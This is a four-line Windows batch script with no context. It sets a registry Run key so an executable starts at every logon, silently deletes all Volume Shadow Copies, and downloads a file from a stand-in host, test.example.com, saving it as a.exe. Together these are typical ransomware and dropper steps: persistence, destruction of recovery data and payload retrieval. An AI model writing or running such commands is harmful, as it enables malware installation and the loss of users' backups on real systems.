@echo off
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v T /d C:\t.exe
vssadmin delete shadows /all /quiet
curl http://test.example.com/a -o a.exe
